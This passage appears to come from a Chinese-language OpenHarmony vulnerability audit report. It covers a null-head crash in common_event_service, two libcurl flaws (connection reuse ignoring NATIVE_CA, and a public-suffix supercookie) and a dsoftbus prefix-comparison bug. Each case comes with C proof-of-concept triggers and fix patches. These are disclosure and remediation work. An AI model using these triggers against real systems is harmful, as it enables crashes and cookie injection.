+        CMLOGE("[ColorMgr] CJ_ColorMgrGetGamma errCode is nullptr");
+        return 0;
+    }
     CMLOGI("[ColorMgr] CJ_ColorMgrGetGamma start");
     auto native = FFIData::GetData<CjColorManager>(id);
     if (native == nullptr) {

```

---

## comevent-cj-setdataparameters-null-head

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/notification/common_event_service |
| 源码文件 | base/notification/common_event_service/interfaces/kits/cj/src/parameter_parse.cpp:160-165（SetDataParameters） |
| 关键行号 | [160, 165] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`base/notification/common_event_service/interfaces/kits/cj/src/parameter_parse.cpp:160-165（SetDataParameters）` 关键行号 [160, 165]，摘自案例目录 `source_snippet.txt`）：

```c
        }
        return;
    }

    void SetDataParameters(CArrParameters parameters, WantParams &wantP)
    {
        for (int i = 0; i < parameters.size; i++) {
            auto head = parameters.head + i;
            auto key = std::string(head->key);
            if (head->valueType == I32_TYPE) { // int32_t
                wantP.SetParam(key, OHOS::AAFwk::Integer::Box(*static_cast<int32_t *>(head->value)));
            } else if (head->valueType == DOUBLE_TYPE) { // double
                wantP.SetParam(key, OHOS::AAFwk::Double::Box(*static_cast<double *>(head->value)));
            } else if (head->valueType == STR_TYPE) { // std::string

```

### 2. 漏洞详细描述

SetDataParameters 以 parameters.size 为循环边界，循环体内 `auto head = parameters.head + i; auto key = std::string(head->key);`——parameters.head 本身未判空。传 {head=NULL,size>0} 时 head+i 为小地址，head->key（偏移 8）在第 164 行解引用即崩。另：head->key 也不判空（os_account 同族在第 163 行有 key 判空，这里是直接 std::string(head->key)）。

**触发条件**：调用 CJ_PublishEventWithData(event, userId, options)，把 options.parameters 置为 {head=NULL,size>0}。调用方 PublishEventWithData 只判 `options.parameters.size != 0` 即进入 SetDataParameters——正是进循环的条件。

**影响路径**：CJ_PublishEventWithData（common_event_manager_ffi.cpp:504）→ CommonEventManagerImpl::PublishEventWithData（common_event_manager_impl.cpp:45）→ SetDataParameters（parameter_parse.cpp:160）

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony common_event_service CJ FFI
 * parameter parse.
 *
 * Case: comevent_cj_setdataparameters_null_head (CWE-476)
 * Source: base/notification/common_event_service/interfaces/kits/cj/src/
 *         parameter_parse.cpp SetDataParameters (L160-...)
 *           for (int i = 0; i < parameters.size; i++) {
 *               auto head = parameters.head + i;
 *               auto key = std::string(head->key);   // head never checked
 *               ...
 * CArrParameters is a CJ struct {CParameters *head; int64_t size;} filled by
 * the caller (CommonEventPublishDataBycj.parameters). Passing {head=NULL,
 * size>0} makes parameters.head + i a small address and head->key dereferences
 * it. Reachable from the exported entry:
 *   CJ_PublishEventWithData(event, userId, options)   (common_event_manager_ffi.cpp:504)
 *     -> CommonEventManagerImpl::PublishEventWithData  (only checks size != 0)
 *     -> SetDataParameters(options.parameters, wantP)
 *
 * This client dlopens the rebuilt library (the CJ FFI library for
 * common_event_service is not produced by this tree's build) and calls the
 * harness shim wt_ce_set_data_parameters(head, size), which forwards to OH's
 * real SetDataParameters with a real AAFwk::WantParams.
 *
 *   ./poc_comevent <libce_parse_rt.so> trigger|control|control0
 *     trigger  : head=NULL, size=1  -> expect SIGSEGV
 *     control  : valid one-element array -> normal return
 *     control0 : head=NULL, size=0  -> loop not entered, normal return
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef struct {
    int8_t valueType;
    char *key;
    void *value;
    int64_t size;
} CParametersStub;

int main(int argc, char **argv)
{
    if (argc != 3) {
        fprintf(stderr, "usage: %s <lib.so> trigger|control|control0\n", argv[0]);
        return 2;
    }
    void *lib = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!lib) {
        fprintf(stderr, "load_error=%s\n", dlerror());
        return 3;
    }
    int (*set_params)(void *, long long) = (int (*)(void *, long long))dlsym(lib, "wt_ce_set_data_parameters");
    if (!set_params) {
        fprintf(stderr, "missing wt_ce_set_data_parameters\n");
        return 4;
    }

    static int32_t ival = 7;
    static CParametersStub one = {0 /* I32_TYPE */, "k", &ival, 0};
    void *head = &one;
    long long size = 1;
    if (!strcmp(argv[2], "trigger")) {
        head = NULL;
    } else if (!strcmp(argv[2], "control0")) {
        head = NULL;
        size = 0;
    }
    printf("case=comevent_setdataparameters_%s head=%s size=%lld\n", argv[2],
           head ? "valid" : "NULL", size);
    fflush(stdout);

    int rc = set_params(head, size);
    printf("case=comevent_setdataparameters_%s returned=%d\n", argv[2], rc);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/common_event_cj/build.sh', 'bash tools/harness/repro/common_event_cj/run.sh trigger   # expect SIGSEGV, run_exit=139', 'bash tools/harness/repro/common_event_cj/run.sh control   # expect returned=0, run_exit=0', 'bash tools/harness/repro/common_event_cj/run.sh control0  # head=NULL size=0 -> run_exit=0']

### 4. 影响分析

**影响的代码模块**：base/notification/common_event_service

**影响的功能模块**：base/notification/common_event_service · interfaces/kits/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 5ee1b4f273fe 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 SetDataParameters 入口对 parameters.head 判空（size<=0 或 head==nullptr 直接返回）；循环内对 head->key 判空后再构造 std::string。见 cases/comevent_cj_setdataparameters_null_head/patch.diff（镜像 patches/comevent_cj_setdataparameters_null_head.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/base/notification/common_event_service/interfaces/kits/cj/src/parameter_parse.cpp
+++ b/base/notification/common_event_service/interfaces/kits/cj/src/parameter_parse.cpp
@@ -159,6 +159,9 @@
 
     void SetDataParameters(CArrParameters parameters, WantParams &wantP)
     {
+        if (parameters.size <= 0 || parameters.head == nullptr) {
+            return;
+        }
         for (int i = 0; i < parameters.size; i++) {
             auto head = parameters.head + i;
             auto key = std::string(head->key);

```

---

## curl_native_ca_reuse

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/curl |
| 源码文件 | third_party/curl/lib/vtls/vtls.c:176（match_ssl_primary_config 枚举 ssl_primary_config 其余字段但未比较 native_ca_store） |
| 关键行号 | — |
| CVE 编号 | CVE-2026-80231 |
| CWE 分类 | CWE-488 |

> 源码片段（`third_party/curl/lib/vtls/vtls.c:176（match_ssl_primary_config 枚举 ssl_primary_config 其余字段但未比较 native_ca_store）` 关键行号 —，摘自案例目录 `source_snippet.txt`）：

```c
#endif
}

static bool
match_ssl_primary_config(struct Curl_easy *data,
                         struct ssl_primary_config *c1,
                         struct ssl_primary_config *c2)
{
  (void)data;

```

### 2. 漏洞详细描述

libcurl reuses an HTTPS connection without checking that both requests used the same CURLSSLOPT_NATIVE_CA disposition, so the second request may be validated in a weaker CA-store context than requested.

**触发条件**：同一主机先后两次 HTTPS 请求间混用 CURLSSLOPT_NATIVE_CA 开关（默认 CA → NATIVE_CA 或反向）；该选项仅 Schannel/GnuTLS 等特定 TLS 后端支持，运行级复现需对应后端环境（Linux 最小构建不触发，本案如实申报为源级）。

**影响路径**：应用在不同请求间对同一主机混用 NATIVE_CA 设置：OH 检出连接匹配逻辑未比较 native_ca_store（grep 零出现；上游 vtls_config.c:144 已修），第二个请求复用既有连接，证书校验语境与请求方指定 CA 来源不一致。

### 3. PoC 源代码

```c
/*
 * CVE-2026-80231 运行验证 PoC — third_party/curl HTTPS 连接复用未校验
 * NATIVE_CA 设置差异（weaker CA-store context 复用）
 *
 * 等价性：OH third_party_curl(f044ac3ac9, 8.8.0 快照) 的连接复用比较
 * match_ssl_primary_config()（lib/vtls/vtls.c:176）枚举了其余全部
 * ssl_primary_config 字段而独缺 native_ca_store（setopt.c 两处赋值、
 * urldata.h 字段定义均在，比较点零出现——见 case.json gap_evidence）。
 * 上游 master vtls_config.c:144 已补该字段比对；官方受影响版本清单含
 * 8.8.0。
 *
 * 触发原理：同一 easy handle 先后两次请求同一 HTTPS 主机，第二次翻转
 * CURLSSLOPT_NATIVE_CA。缺陷版：两条连接被判"配置相同"而复用——第二次
 * 请求在比其请求更弱的 CA 存储上下文中完成证书校验；修复版：配置不同
 * 不复用、重建连接。
 *
 * 用法：./poc_curl_native_ca [https-url]（默认 https://www.openharmony.cn）
 *
 * 判读（需 CURLSSLOPT_NATIVE_CA 生效的 TLS 后端：Windows/Schannel 或
 * GnuTLS 构建；Linux+OpenSSL 构建该选项不生效，程序会如实提示）：
 *   打印每次请求的 CURLINFO_NUM_CONNECTS：
 *     req1(default CA)      = 1 新建（两版一致）
 *     req2(翻转为 NATIVE_CA)= 0 复用（缺陷观测）/ = 1 重建（修复版）
 *     req3(control 同选项)  = 0 复用（两版一致，无回归）
 *
 * 环境门槛（如实申报）：报告方 Linux 最小构建无对应后端，不能触发运行级
 * 观测，本案以源级三侧对照申报（见 case.json）；本 PoC 提供该路径的完整
 * 可执行验证程序，供具备 Schannel/GnuTLS 环境的复核方一键运行。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <curl/curl.h>

static size_t drop(char *ptr, size_t size, size_t nmemb, void *ud)
{
    (void)ptr; (void)ud;
    return size * nmemb;
}

int main(int argc, char **argv)
{
    const char *url = argc > 1 ? argv[1] : "https://www.openharmony.cn";
    const curl_version_info_data *vi = curl_version_info(CURLVERSION_NOW);
    printf("case=curl_native_ca backend=%s version=%s\n",
           vi->ssl_version ? vi->ssl_version : "none", vi->version);

    CURL *curl = curl_easy_init();
    if (!curl) return 3;
    curl_easy_setopt(curl, CURLOPT_URL, url);
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, drop);
    curl_easy_setopt(curl, CURLOPT_FOLLOWLOCATION, 0L);
    curl_easy_setopt(curl, CURLOPT_TIMEOUT, 15L);

    long steps[3] = {0, CURLSSLOPT_NATIVE_CA, 0};
    const char *labels[3] = {"req1_default_ca", "req2_native_ca_flipped", "req3_default_ca_control"};
    int failed = 0;
    for (int i = 0; i < 3; i++) {
        curl_easy_setopt(curl, CURLOPT_SSL_OPTIONS, steps[i]);
        CURLcode rc = curl_easy_perform(curl);
        long connects = -1;
        if (rc == CURLE_OK)
            curl_easy_getinfo(curl, CURLINFO_NUM_CONNECTS, &connects);
        else
            failed = 1;
        printf("case=curl_native_ca %s rc=%d(%s) num_connects=%ld\n",
               labels[i], (int)rc, curl_easy_strerror(rc), connects);
    }
    curl_easy_cleanup(curl);
    if (failed)
        printf("判读提示：存在失败请求——若 backend 为 OpenSSL 系则 NATIVE_CA 不生效，"
               "运行级判读需 Schannel/GnuTLS 环境（见文件头）；网络不可达同样会失败\n");
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照（无运行级 PoC，如实申报）：a) 上游 curl master vtls_config.c:144 连接比较含 native_ca_store；b) OH 检出 grep -rn native_ca_store 仅 setopt.c 两处赋值与 urldata.h 字段定义，连接匹配零出现；c) 官方受影响清单含 8.8.0（OH 快照基线）。运行级复现路径：Windows+Schannel 下同主机两请求切换 CURLSSLOPT_NATIVE_CA，CURLINFO_NUM_CONNECTS 观测复用差异。

### 4. 影响分析

**影响的代码模块**：third_party/curl

**影响的功能模块**：third_party/curl · lib/vtls

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

上游修复口径：match_ssl_primary_config() 的配置字段枚举补入 native_ca_store，使 HTTPS 连接复用时校验原生 CA 存储设置差异（字段枚举遗漏定位见 case.json oh_source.gap_evidence 与工单 OHSA26-092209031 源码级证据评论）。

**修复补丁**（`patch.diff`）：
```diff
# 修复建议补丁（curl_native_ca_reuse）
# 口径：match_ssl_primary_config 补入 native_ca_store 字段比对（上游 master vtls_config.c:144 同口径），使 NATIVE_CA 开关不同的两条 HTTPS 连接不再被复用。
# 基线：/home/beichen/oh 官方完整树对应仓（见 case.json oh_source）
# 生成：2026-10-17，由原始源文件机械生成（scratch 副本编辑，树内文件未动）
--- a/third_party/curl/lib/vtls/vtls.c
+++ b/third_party/curl/lib/vtls/vtls.c
@@ -181,6 +181,7 @@
   if((c1->version == c2->version) &&
      (c1->version_max == c2->version_max) &&
      (c1->ssl_options == c2->ssl_options) &&
+     (c1->native_ca_store == c2->native_ca_store) &&
      (c1->verifypeer == c2->verifypeer) &&
      (c1->verifyhost == c2->verifyhost) &&
      (c1->verifystatus == c2->verifystatus) &&

```

---

## curl_psl_supercookie

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/curl |
| 源码文件 | third_party/curl/lib/cookie.c（Set-Cookie Domain 解析、PSL 校验与 tailmatch 置位路径） |
| 关键行号 | — |
| CVE 编号 | CVE-2026-82209 |
| CWE 分类 | CWE-201 |

> 源码片段（`third_party/curl/lib/cookie.c（Set-Cookie Domain 解析、PSL 校验与 tailmatch 置位路径）` 关键行号 —，摘自案例目录 `source_snippet.txt`）：

```c
   * Check if the domain is a Public Suffix and if yes, ignore the cookie. We
   * must also check that the data handle isn't NULL since the psl code will
   * dereference it.
   */
  if(data && (domain && co->domain && !Curl_host_is_ipnum(co->domain))) {
    bool acceptable = FALSE;
    char lcase[256];
    char lcookie[256];
    size_t dlen = strlen(domain);
    size_t clen = strlen(co->domain);
    /* trim trailing dots */
    if(dlen && (domain[dlen - 1] == '.'))
      dlen--;
    if(clen && (co->domain[clen - 1] == '.'))
      clen--;
    if((dlen < sizeof(lcase)) && (clen < sizeof(lcookie))) {
      const psl_ctx_t *psl = Curl_psl_use(data);
      if(psl) {
        /* the PSL check requires lowercase domain name and pattern */
        Curl_strntolower(lcase, domain, dlen);
        lcase[dlen] = 0;
        Curl_strntolower(lcookie, co->domain, clen);
        lcookie[clen] = 0;
        acceptable = psl_is_cookie_domain_acceptable(psl, lcase, lcookie);
        Curl_psl_release(data);
      }
      else
        infof(data, "libpsl problem, rejecting cookie for satety");
    }

    if(!acceptable) {
      infof(data, "cookie '%s' dropped, domain '%s' must not "
                  "set cookies for '%s'", co->name, domain, co->domain);
      freecookie(co);
      return NULL;
    }
  }
#endif

  /* A non-secure cookie may not overlay an existing secure cookie. */
  myhash = cookiehash(co->domain);
  clist = c->cookies[myhash];
  while(clist) {
    if(strcasecompare(clist->name, co->name)) {
      /* the names are identical */
      bool matching_domains = FALSE;

      if(clist->domain && co->domain) {
        if(strcasecompare(clist->domain, co->domain))

```

### 2. 漏洞详细描述

With libpsl enabled, libcurl accepts a cookie whose Domain equals the request host when that host is itself a public suffix, keeping tailmatch=TRUE — a supercookie matching all subdomains of the suffix.

**触发条件**：libcurl 启用 USE_LIBPSL 与 cookie 引擎；请求的是本身属于公共后缀的主机（如 localhost），响应下发 Set-Cookie: Domain=<该主机名>；缺陷下 cookie 以 .主机名（tailmatch=TRUE）入库，对同后缀任意子域生效。

**影响路径**：目标使用 libcurl 且启用 USE_LIBPSL+cookie 引擎，访问主机名恰为公共后缀的服务端点（localhost 类本地服务/特殊内网域）；攻击者控制该主机响应下发 Set-Cookie: Domain=<公共后缀主机名> → cookie 以 .主机名 通配域入库，对同后缀任意子域可注入/读取（会话固定/跨子域跟踪），不直接代码执行。

### 3. PoC 源代码

```c
/*
 * PoC: CVE-2026-82209 / curl-psl-supercookie-tailmatch
 *
 * Standalone libcurl PoC (public API only, loopback network only).
 * An in-process HTTP server answers on 127.0.0.1 and the client requests
 * http://localhost:PORT/ (pinned to 127.0.0.1 via CURLOPT_RESOLVE).
 * libpsl lists "localhost" as a public suffix.
 *
 * Modes (argv[1]):
 *   psl-supercookie  server sets "Set-Cookie: flavor=bad; Domain=localhost"
 *                    VULNERABLE  -> cookie stored with tailmatch (domain
 *                                   field reported with a leading dot)
 *                    FIXED       -> tailmatch cleared (no leading dot)
 *   non-psl-control  Domain=poc.localhost (not a suffix): tailmatch retained
 *                    on BOTH original and patched builds (no regression).
 *
 * Exit codes: 0 = expectation met, 1 = expectation violated, 2 = transport
 * error (never treated as a verdict). Expectation is printed as
 * "CASE_OK <mode> tailmatch=<0|1>" for machine classification.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <curl/curl.h>

static int make_listener(uint16_t *port_out) {
  int fd = socket(AF_INET, SOCK_STREAM, 0);
  if(fd < 0) return -1;
  struct sockaddr_in addr;
  memset(&addr, 0, sizeof(addr));
  addr.sin_family = AF_INET;
  addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
  addr.sin_port = 0;
  if(bind(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) { close(fd); return -1; }
  socklen_t len = sizeof(addr);
  if(getsockname(fd, (struct sockaddr *)&addr, &len) < 0) { close(fd); return -1; }
  if(listen(fd, 1) < 0) { close(fd); return -1; }
  *port_out = ntohs(addr.sin_port);
  return fd;
}

struct server_cfg { int fd; const char *set_cookie; int served; };

static void *serve_once(void *arg) {
  struct server_cfg *cfg = (struct server_cfg *)arg;
  int c = accept(cfg->fd, NULL, NULL);
  if(c < 0) return NULL;
  char buf[4096];
  ssize_t n = recv(c, buf, sizeof(buf) - 1, 0);
  (void)n;
  char response[1024];
  int len = snprintf(response, sizeof(response),
      "HTTP/1.1 200 OK\r\n"
      "Content-Type: text/plain\r\n"
      "Set-Cookie: %s\r\n"
      "Content-Length: 2\r\n"
      "Connection: close\r\n"
      "\r\nhi", cfg->set_cookie);
  if(len > 0) (void)send(c, response, (size_t)len, 0);
  /* drain any second request (redirect/follow-ups none expected) */
  shutdown(c, SHUT_WR);
  close(c);
  cfg->served = 1;
  return NULL;
}

static size_t drop(void *ptr, size_t sz, size_t nm, void *ud) {
  (void)ptr; (void)ud; return sz * nm;
}

/* Returns 1 if any cookie's domain starts with '.', else 0; -1 on error. */
static int any_tailmatch_dot(struct curl_slist *cookies, const char *needle) {
  for(struct curl_slist *it = cookies; it; it = it->next) {
    /* Netscape line: domain \t flag \t path \t secure \t expiry \t name \t value */
    if(strncmp(it->data, needle, strlen(needle)) == 0 && it->data[0] == '.')
      return 1;
    if(it->data[0] == '.' && strstr(it->data, needle))
      return 1;
  }
  return 0;
}

int main(int argc, char **argv) {
  if(argc < 2) { fprintf(stderr, "usage: %s <psl-supercookie|non-psl-control>\n", argv[0]); return 2; }
  const char *mode = argv[1];
  const char *set_cookie;
  int expect_tailmatch;   /* what the ORIGINAL (vulnerable) build produces */
  if(strcmp(mode, "psl-supercookie") == 0) {
    set_cookie = "flavor=bad; Domain=localhost; Path=/";
    expect_tailmatch = 1;   /* vulnerable keeps tailmatch; fix clears it */
  } else if(strcmp(mode, "non-psl-control") == 0) {
    set_cookie = "flavor=good; Domain=poc.localhost; Path=/";
    expect_tailmatch = 1;   /* retained on both builds */
  } else { fprintf(stderr, "unknown mode\n"); return 2; }
  const int control_host = (strcmp(mode, "non-psl-control") == 0);
  const char *host = control_host ? "poc.localhost" : "localhost";

  uint16_t port = 0;
  int fd = make_listener(&port);
  if(fd < 0) { perror("listener"); return 2; }
  struct server_cfg cfg = { fd, set_cookie, 0 };
  pthread_t th;
  if(pthread_create(&th, NULL, serve_once, &cfg) != 0) { close(fd); return 2; }

  char url[128], resolve[64];
  snprintf(url, sizeof(url), "http://%s:%u/", host, (unsigned)port);
  snprintf(resolve, sizeof(resolve), "%s:%u:127.0.0.1", host, (unsigned)port);

  CURL *curl = curl_easy_init();
  if(!curl) { close(fd); return 2; }
  struct curl_slist *res = curl_slist_append(NULL, resolve);
  curl_easy_setopt(curl, CURLOPT_URL, url);
  curl_easy_setopt(curl, CURLOPT_RESOLVE, res);
  curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, drop);
  curl_easy_setopt(curl, CURLOPT_COOKIEFILE, "");  /* enable cookie engine */
  CURLcode rc = curl_easy_perform(curl);

  int verdict = -1;
  if(rc == CURLE_OK) {
    struct curl_slist *cookies = NULL;
    if(curl_easy_getinfo(curl, CURLINFO_COOKIELIST, &cookies) == CURLE_OK && cookies) {
      const char *needle = (strcmp(mode, "psl-supercookie") == 0) ? "localhost" : "poc.localhost";
      verdict = any_tailmatch_dot(cookies, needle);
      curl_slist_free_all(cookies);
    } else {
      verdict = -1;
    }
  }
  curl_slist_free_all(res);
  curl_easy_cleanup(curl);
  pthread_join(th, NULL);
  close(fd);

  if(verdict < 0) { fprintf(stderr, "no cookie observation\n"); return 2; }
  printf("CASE_OK %s tailmatch=%d\n", mode, verdict);
  /* Both modes: the ORIGINAL build must show tailmatch=1.
     The PATCHED build differs only in psl-supercookie (tailmatch=0). */
  return (verdict == expect_tailmatch) ? 0 : 1;
}

```

**PoC 使用方法**：
源码等价运行级（curl-8.8.0，OH lib/cookie.c 与其逐文件 diff 84 行等价）：./configure --without-ssl --with-libpsl && make -C lib；clang -fsanitize=address,undefined -I<curl>/include poc.c <curl>/lib/.libs/libcurl.a -lpsl -lpthread -o probe；./probe psl-supercookie：原版 tailmatch=1（域字段 .localhost，漏洞行为）→ 应用 patch.diff 重建 → tailmatch=0（修复生效）；non-psl-control 对照两侧均 1（无回归）。

libcurl sources (OH tree) built with USE_LIBPSL; libpsl dev package; POSIX sockets (loopback only)

### 4. 影响分析

**影响的代码模块**：third_party/curl

**影响的功能模块**：third_party/curl · lib

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 95c1e891（2026-08-28）：请求主机或 Domain 本身命中公共后缀时不得保留通配 tailmatch（清除 tailmatch/拒绝该 Domain），使 cookie 仅精确匹配该主机；同步回移回归测试 test798/test2318。补丁见 cases/curl_psl_supercookie/patch.diff（镜像 patches/curl_psl_supercookie.patch）。

**修复补丁**（`patch.diff`）：
```diff
# Narrow fix for CVE-2026-82209 adapted to OpenHarmony third_party/curl
# (upstream 95c1e891 assumes the is_public_suffix() wrapper introduced by a
# later refactor; OH's 20260819-snapshot cookie.c checks PSL inline).
# Core semantics preserved verbatim: an accepted cookie whose domain is
# itself a public suffix must not stay tailmatching.
#
# Apply against lib/cookie.c @ f044ac3 (sha256 0327ce5c...).
--- a/lib/cookie.c
+++ b/lib/cookie.c
@@ -1049,6 +1049,14 @@
         Curl_strntolower(lcookie, co->domain, clen);
         lcookie[clen] = 0;
         acceptable = psl_is_cookie_domain_acceptable(psl, lcase, lcookie);
+
+        /* CVE-2026-82209: if the cookie is acceptable, but is set for a PSL
+           domain, then it cannot be tailmatching */
+        if(acceptable && co->tailmatch &&
+           curl_strequal(co->domain, domain) &&
+           psl_is_public_suffix(psl, lcookie))
+          co->tailmatch = FALSE;
+
         Curl_psl_release(data);
       }
       else

```

---

## dsoftbus-compress-flag-prefix-cmp

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/communication/dsoftbus |
| 源码文件 | core/authentication/src/auth_session_json.c:2380-2398（SetCompressFlag） |
| 关键行号 | [2380, 2398] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-697 |

> 源码片段（`core/authentication/src/auth_session_json.c:2380-2398（SetCompressFlag）` 关键行号 [2380, 2398]，摘自案例目录 `source_snippet.txt`）：

```c
        AUTH_LOGE(AUTH_FSM, "devIpHash is mismatch");
        return true;
    }
    return false;
}

static void SetCompressFlag(const char *compressCapa, bool *sessionSupportFlag)
{
    const NodeInfo *node = LnnGetLocalNodeInfo();
    if (node == NULL) {
        return;
    }
    bool isRemoteSupportCompress = false;
    if (strncmp(compressCapa, TRUE_STRING_TAG, strlen(compressCapa)) == 0) {
        isRemoteSupportCompress = true;
    } else {
        isRemoteSupportCompress = false;
    }
    if (IsFeatureSupport(node->feature, BIT_INFO_COMPRESS) && isRemoteSupportCompress) {
        *sessionSupportFlag = true;
        AUTH_LOGI(AUTH_FSM, "local-remote all support deviceinfo compress");
    } else {
        *sessionSupportFlag = false;
    }
}

static int32_t VerifyExchangeIdTypeAndInfo(AuthSessionInfo *info, int32_t idType, char *anonyUdid)
{
    char peerUdid[UDID_BUF_LEN] = { 0 };
    bool isExchangeUdid = true;
    if (idType == EXCHANGE_NETWORKID) {
        if (GetPeerUdidByNetworkId(info->udid, peerUdid, UDID_BUF_LEN) != SOFTBUS_OK) {
            AUTH_LOGE(AUTH_FSM, "get peer udid fail, peer networkId=%{public}s", AnonymizeWrapper(anonyUdid));
            info->idType = EXCHANGE_FAIL;
            (void)memset_s(info->udid, sizeof(info->udid), 0, sizeof(info->udid));
        } else {
            if (GetIsExchangeUdidByNetworkId(info->udid, &isExchangeUdid) == SOFTBUS_OK && isExchangeUdid) {
                AUTH_LOGE(AUTH_FSM, "need exchange udid, peer udid=%{public}s", AnonymizeWrapper(anonyUdid));

```

### 2. 漏洞详细描述

SetCompressFlag 用 strncmp(compressCapa, TRUE_STRING_TAG, strlen(compressCapa)) 判断对端能力串是否等于 "true"——比较长度取自对端数据而非常量。"t"/"tr"/"tru" 及空串（n=0 时 strncmp 恒相等）都会使 isRemoteSupportCompress=true。同文件 L717 的同类判断用的是 strlen(TRUE_STRING_TAG)（常量长度），对照可证此处是笔误。

**触发条件**：对端在设备信息交换阶段把 supportInfoCompress 置为 "true" 的任一前缀（"t" / "tr" / "tru" / 空串）；本地 L2559 的分支（link type 不为 WIFI/USB/SESSION_KEY）即进入 SetCompressFlag，随后 isSupportCompress 被置 true，SetCompressFlagByAuthInfo（auth_session_message.c:199-213）据此对 deviceInfo 消息做 DataCompress。

**影响路径**：对端设备信息 JSON 的 supportInfoCompress → OptString（auth_session_json.c:2561）→ SetCompressFlag（2562）→ L2387 strncmp；连接类型不是 WIFI/USB/SESSION_KEY 时进入

### 3. PoC 源代码

```c
/* Reproduction driver for dsoftbus SetCompressFlag prefix comparison (CWE-697).
 *
 * Case: dsoftbus_compress_flag_prefix_cmp
 * Defect: foundation/communication/dsoftbus core/authentication/src/auth_session_json.c:2380-2398
 *     if (strncmp(compressCapa, TRUE_STRING_TAG, strlen(compressCapa)) == 0)
 * strncmp is given strlen(compressCapa) — the peer-controlled string length —
 * instead of strlen(TRUE_STRING_TAG). Any prefix of "true", including the empty
 * string (n == 0, always equal), sets isRemoteSupportCompress = true.
 *
 * Same as tools/harness/repro/dsoftbus_compress_cmp/harness.c: SetCompressFlag
 * is included verbatim (extracted.inc), IsFeatureSupport is the upstream
 * implementation, LnnGetLocalNodeInfo/NodeInfo are doubles.
 *
 *   bash tools/harness/repro/dsoftbus_compress_cmp/build.sh            trigger
 *   bash tools/harness/repro/dsoftbus_compress_cmp/build.sh control    "true"/"false"
 */
/* Equivalent harness for dsoftbus SetCompressFlag length-from-peer comparison.
 *
 * Case: dsoftbus_auth_compress_flag_prefix_cmp
 * Defect: core/authentication/src/auth_session_json.c:2380-2398
